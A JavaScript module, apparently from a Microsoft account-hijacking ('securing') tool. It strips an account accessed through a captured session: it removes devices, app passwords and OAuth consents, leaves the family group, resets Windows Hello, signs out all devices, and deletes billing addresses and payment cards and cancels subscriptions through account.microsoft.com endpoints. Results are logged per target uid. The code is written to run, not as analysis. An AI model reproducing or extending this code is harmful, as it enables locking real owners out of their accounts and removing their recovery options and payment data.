const {
    updateStatus,
    updateExtraInformation
} = require("../process/helpers");
const removeDevices = require("../devices/removeDevices");
const removeConsents = require("../consents/removeConsents");
const removeAppPasswords = require("../secure/removepw");
const resetWindowsHello = require("../logout/resetWindowsHello");
const signoutFromAllDevices = require("../logout/signoutFromAllDevices");
const leaveFamily = require("../family/leaveFamily");
const getFamily = require("../family/getFamily");

const timeTracker = () => {
    const startTime = Date.now();
    return {
        end: (sectionName) => {
            const endTime = Date.now();
            const duration = (endTime - startTime) / 1000;
            console.log(`Section "${sectionName}" completed in ${duration.toFixed(2)} seconds`);
            return duration;
        }
    };
};

/*
- Remove devices if enabled
- Remove app passwords if needed
- Revoke OAuth app consents if enabled
- Leave Microsoft family
- Remove Exploit
- Sign out from all devices if applicable
*/






module.exports = async function removesection(settings, signout, exploit, uid, axios, securityParameters) {
    const tracker = timeTracker();

    let family = await getFamily(axios)

    const promises = [];





    /// TD: Fix verificationtoken?

    if (settings.removedevices) {
        promises.push(
            (async () => {
                const devicesr = await removeDevices(axios);
                console.log(`devices removed: ${devicesr}`);

                let devicesremoved;
                if (devicesr === 0) {
                    devicesremoved = {
                        status: false,
                        reason: "Couldn't find or failed."
                    };
                } else {
                    devicesremoved = {
                        status: true,
                        reason: devicesr
                    };
                }

                await updateExtraInformation(uid, "devicestatus", JSON.stringify(devicesremoved));
            })()
        );
    } else {
        promises.push(
            (async () => {
                const devicesremoved = {
                    status: false,
                    reason: "Option is disabled."
                };
                await updateExtraInformation(uid, "devicestatus", JSON.stringify(devicesremoved));
            })()
        );
    }


    if (settings.oauthapps) {
        promises.push(
            (async () => {
                const statusoauths = await removeConsents(axios);
                console.log(`Failed to remove ${statusoauths} oAuths!`)
                await updateStatus(uid, "oauths", statusoauths);
            })()
        );
    } else {
        promises.push(
            updateStatus(uid, "oauths", "Option is disabled.")
        );
    }
    
    let ex = {};
    try { ex = settings.extra_settings ? JSON.parse(settings.extra_settings) : {}; } catch (_) {}
    const shouldLeaveFamily = ex.leave_family !== false;

    if (family && shouldLeaveFamily){
    if (family?.Members?.length > 0) {
        promises.push(
            (async () => {
                const familysecured = await leaveFamily(axios);
                const d = JSON.stringify(familysecured);
                console.log(`${d} < family secured!`);
                await updateExtraInformation(uid, "leftfamily", familysecured);
            })()
        );
    } else {
        promises.push(
            updateExtraInformation(uid, "leftfamily", "None")
        );
    }
    } else{
                promises.push(
            (async () => {
                await updateExtraInformation(uid, "leftfamily", "Failed to grab family!");
            })()
        );
    }

    if (exploit) {
        promises.push(
            (async () => {
                const exploitRemoved = await resetWindowsHello(axios);
                await updateExtraInformation(uid, "exploit", exploitRemoved ? "True" : "False");
            })()
        );
    } else {
        promises.push(
            (async () => {
                await updateExtraInformation(uid, "exploit", "Option is disabled");
            })()
        );
    }

    if (signout === true || signout === 1) {
        promises.push(
            (async () => {
                const signedout = await signoutFromAllDevices(axios);
                await updateExtraInformation(uid, "signout", signedout ? "True" : "False");
            })()
        );
    } else if (signout === false || signout === 0) {
        promises.push(
            (async () => {
                await updateExtraInformation(uid, "signout", "Option is disabled.");
            })()
        );
    }

    if (ex.remove_addresses) {
        promises.push(
            (async () => {
                try {
                    const addrRes = await axios.get('https://account.microsoft.com/billing/api/addresses', { validateStatus: () => true });
                    const addrs = Array.isArray(addrRes?.data?.addresses) ? addrRes.data.addresses : [];
                    for (const a of addrs) {
                        if (a?.id) {
                            await axios.delete(`https://account.microsoft.com/billing/api/addresses/${encodeURIComponent(a.id)}`, { validateStatus: () => true }).catch(() => {});
                        }
                    }
                    await updateExtraInformation(uid, "remove_addresses", addrs.length ? `Removed ${addrs.length}` : "None found");
                } catch (_) {
                    await updateExtraInformation(uid, "remove_addresses", "Attempted");
                }
            })()
        );
    }

    if (ex.remove_cards) {
        promises.push(
            (async () => {
                try {
                    const piRes = await axios.get('https://account.microsoft.com/billing/api/payment-instruments', { validateStatus: () => true });
                    const instruments = Array.isArray(piRes?.data?.paymentInstruments) ? piRes.data.paymentInstruments : (Array.isArray(piRes?.data) ? piRes.data : []);
                    let removedCount = 0;
                    for (const inst of instruments) {
                        const instId = inst?.id || inst?.paymentInstrumentId;
                        if (!instId) continue;
                        const del = await axios.delete(`https://account.microsoft.com/billing/api/payment-instruments/${encodeURIComponent(instId)}`, { validateStatus: () => true }).catch(() => null);
                        if (del && del.status >= 200 && del.status < 300) removedCount++;
                    }
                    await updateExtraInformation(uid, "remove_cards", instruments.length ? `Removed ${removedCount}/${instruments.length}` : "None found");
                } catch (_) {
                    await updateExtraInformation(uid, "remove_cards", "Attempted");
                }
            })()
        );
    }
    if (ex.cancel_subs) {
        promises.push(
            (async () => {
                try {
                    const subRes = await axios.get('https://account.microsoft.com/billing/api/subscriptions', { validateStatus: () => true });
                    const subs = Array.isArray(subRes?.data?.subscriptions) ? subRes.data.subscriptions : (Array.isArray(subRes?.data) ? subRes.data : []);
                    let canceledCount = 0;
                    for (const s of subs) {
                        const subId = s?.id || s?.subscriptionId;
                        if (!subId) continue;
                        const cancel = await axios.post(`https://account.microsoft.com/billing/api/subscriptions/${encodeURIComponent(subId)}/cancel`, {}, { validateStatus: () => true }).catch(() => null);
                        if (cancel && cancel.status >= 200 && cancel.status < 300) canceledCount++;
                    }
                    await updateExtraInformation(uid, "cancel_subs", subs.length ? `Canceled ${canceledCount}/${subs.length}` : "None found");
                } catch (_) {
                    await updateExtraInformation(uid, "cancel_subs", "Attempted");
                }
            })()
        );
    }

    await Promise.all(promises);

    tracker.end("Total Remove Section");
};
